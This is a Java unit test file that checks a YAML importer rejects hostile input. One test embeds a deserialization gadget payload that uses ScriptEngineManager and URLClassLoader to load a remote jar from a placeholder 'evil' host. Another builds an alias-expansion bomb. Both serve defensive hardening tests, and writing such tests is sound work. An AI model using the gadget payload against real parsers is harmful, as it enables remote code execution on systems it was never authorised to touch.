package com.cupoftea.security;

import org.junit.jupiter.api.Test;

import com.cupoftea.CupOfTea;
import com.cupoftea.exceptions.ImportException;
import com.cupoftea.importers.YamlImporter;

import static org.junit.jupiter.api.Assertions.assertThrows;

class YamlSecurityHardeningTest {

    @Test
    void rejectsArbitraryJavaClassTag() {
        String payload = """
                - !!javax.script.ScriptEngineManager [
                    !!java.net.URLClassLoader [[
                      !!java.net.URL ["http://example.invalid/evil.jar"]
                    ]]
                  ]
                """;
        YamlImporter importer = new YamlImporter(new CupOfTea());
        assertThrows(ImportException.class, () -> importer.importFromYaml(payload));
    }

    @Test
    void rejectsDuplicateKeys() {
        String payload = """
                - name: alice
                  name: bob
                """;
        YamlImporter importer = new YamlImporter(new CupOfTea());
        assertThrows(ImportException.class, () -> importer.importFromYaml(payload));
    }

    @Test
    void rejectsExcessiveAliasExpansion() {
        StringBuilder sb = new StringBuilder();
        sb.append("- a: &a [\"x\"]\n");
        sb.append("  b: [");
        for (int i = 0; i < 60; i++) {
            if (i > 0) {
                sb.append(", ");
            }
            sb.append("*a");
        }
        sb.append("]\n");
        YamlImporter importer = new YamlImporter(new CupOfTea());
        assertThrows(ImportException.class, () -> importer.importFromYaml(sb.toString()));
    }
}
